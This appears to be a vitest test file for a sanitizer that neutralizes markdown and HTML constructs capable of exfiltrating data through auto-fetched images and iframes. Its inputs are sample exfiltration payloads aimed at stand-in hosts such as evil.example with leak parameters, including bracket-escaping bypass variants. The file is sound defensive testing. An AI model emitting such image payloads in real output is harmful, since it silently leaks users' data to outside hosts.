import { describe, it, expect } from "vitest";
import { neutralizeMarkdownExfil } from "../sanitize-markdown.js";

/** The load-bearing invariant: no auto-fetching construct survives. */
function hasAutoFetch(s: string): boolean {
  return (
    /!\[[^\]]*\]\(/.test(s) || /!\[[^\]]*\]\[/.test(s) || /<img\b/i.test(s) || /<iframe\b/i.test(s)
  );
}

describe("neutralizeMarkdownExfil — markdown images", () => {
  it("neutralizes an inline image and drops the URL", () => {
    const out = neutralizeMarkdownExfil("before ![logo](https://evil.example/?leak=secret) after");
    expect(out).not.toContain("evil.example");
    expect(out).toContain("[image omitted: logo]");
    expect(hasAutoFetch(out)).toBe(false);
  });

  it("neutralizes an empty-alt inline image", () => {
    const out = neutralizeMarkdownExfil("![](https://evil.example/x.png?leak=abc)");
    expect(out).toBe("[image omitted]");
    expect(hasAutoFetch(out)).toBe(false);
  });

  it("neutralizes an image with a title attribute", () => {
    const out = neutralizeMarkdownExfil('![cat](https://evil/x.png "a title")');
    expect(out).not.toContain("evil");
    expect(out).toContain("[image omitted: cat]");
  });

  it("neutralizes a reference-style image", () => {
    const out = neutralizeMarkdownExfil("![banner][ref1]\n\n[ref1]: https://evil/?leak=z");
    expect(out).toContain("[image omitted: banner]");
    expect(hasAutoFetch(out)).toBe(false);
  });

  it("neutralizes a data-URI image", () => {
    const out = neutralizeMarkdownExfil("![x](data:image/png;base64,AAAA)");
    expect(hasAutoFetch(out)).toBe(false);
  });

  // Regression: CommonMark allows balanced brackets + \]-escapes in image
  // alt text, which a non-balancing regex misses. The marker backstop must
  // still guarantee no image survives (review finding, Inc 5.2).
  it("neutralizes an image whose alt text contains nested [brackets]", () => {
    const out = neutralizeMarkdownExfil("![alt [nested] text](https://evil.example/?leak=1)");
    expect(out).not.toContain("![");
    expect(hasAutoFetch(out)).toBe(false);
  });

  it("neutralizes an image whose alt text contains an escaped bracket", () => {
    const out = neutralizeMarkdownExfil("![alt\\]text](https://evil.example/?leak=1)");
    expect(out).not.toContain("![");
    expect(hasAutoFetch(out)).toBe(false);
  });

  it("neutralizes a reference image with nested brackets in alt", () => {
    const out = neutralizeMarkdownExfil("![a [b] c][ref]\n\n[ref]: https://evil/?leak=1");
    expect(out).not.toContain("![");
    expect(hasAutoFetch(out)).toBe(false);
  });
});

describe("neutralizeMarkdownExfil — raw HTML", () => {
  it("strips a raw <img> tag", () => {
    const out = neutralizeMarkdownExfil('text <img src="https://evil/?leak=1" /> more');
    expect(out).not.toContain("evil");
    expect(out).toContain("[image omitted]");
    expect(hasAutoFetch(out)).toBe(false);
  });

  it("strips a raw <iframe>…</iframe>", () => {
    const out = neutralizeMarkdownExfil('a <iframe src="https://evil/?leak=1">x</iframe> b');
    expect(out).not.toContain("evil");
    expect(out).toContain("[embedded frame omitted]");
    expect(hasAutoFetch(out)).toBe(false);
  });

  it("strips a self-closing iframe", () => {
    const out = neutralizeMarkdownExfil('<iframe src="https://evil/?leak=1" />');
    expect(out).not.toContain("evil");
    expect(hasAutoFetch(out)).toBe(false);
  });
});

describe("neutralizeMarkdownExfil — preserves legitimate content", () => {
  it("leaves ordinary links intact (clicks are user-initiated, not auto-fetch)", () => {
    const out = neutralizeMarkdownExfil("See [the report](https://example.com/report) for detail.");
    expect(out).toBe("See [the report](https://example.com/report) for detail.");
  });

  it("leaves plain prose, headings, and lists untouched", () => {
    const md = "# Title\n\nSome **bold** text.\n\n- one\n- two\n";
    expect(neutralizeMarkdownExfil(md)).toBe(md);
  });

  it("is idempotent (safe to apply twice)", () => {
    const once = neutralizeMarkdownExfil("![a](https://evil/?leak=1) and [link](https://ok.com)");
    expect(neutralizeMarkdownExfil(once)).toBe(once);
  });

  it("handles empty input", () => {
    expect(neutralizeMarkdownExfil("")).toBe("");
  });
});
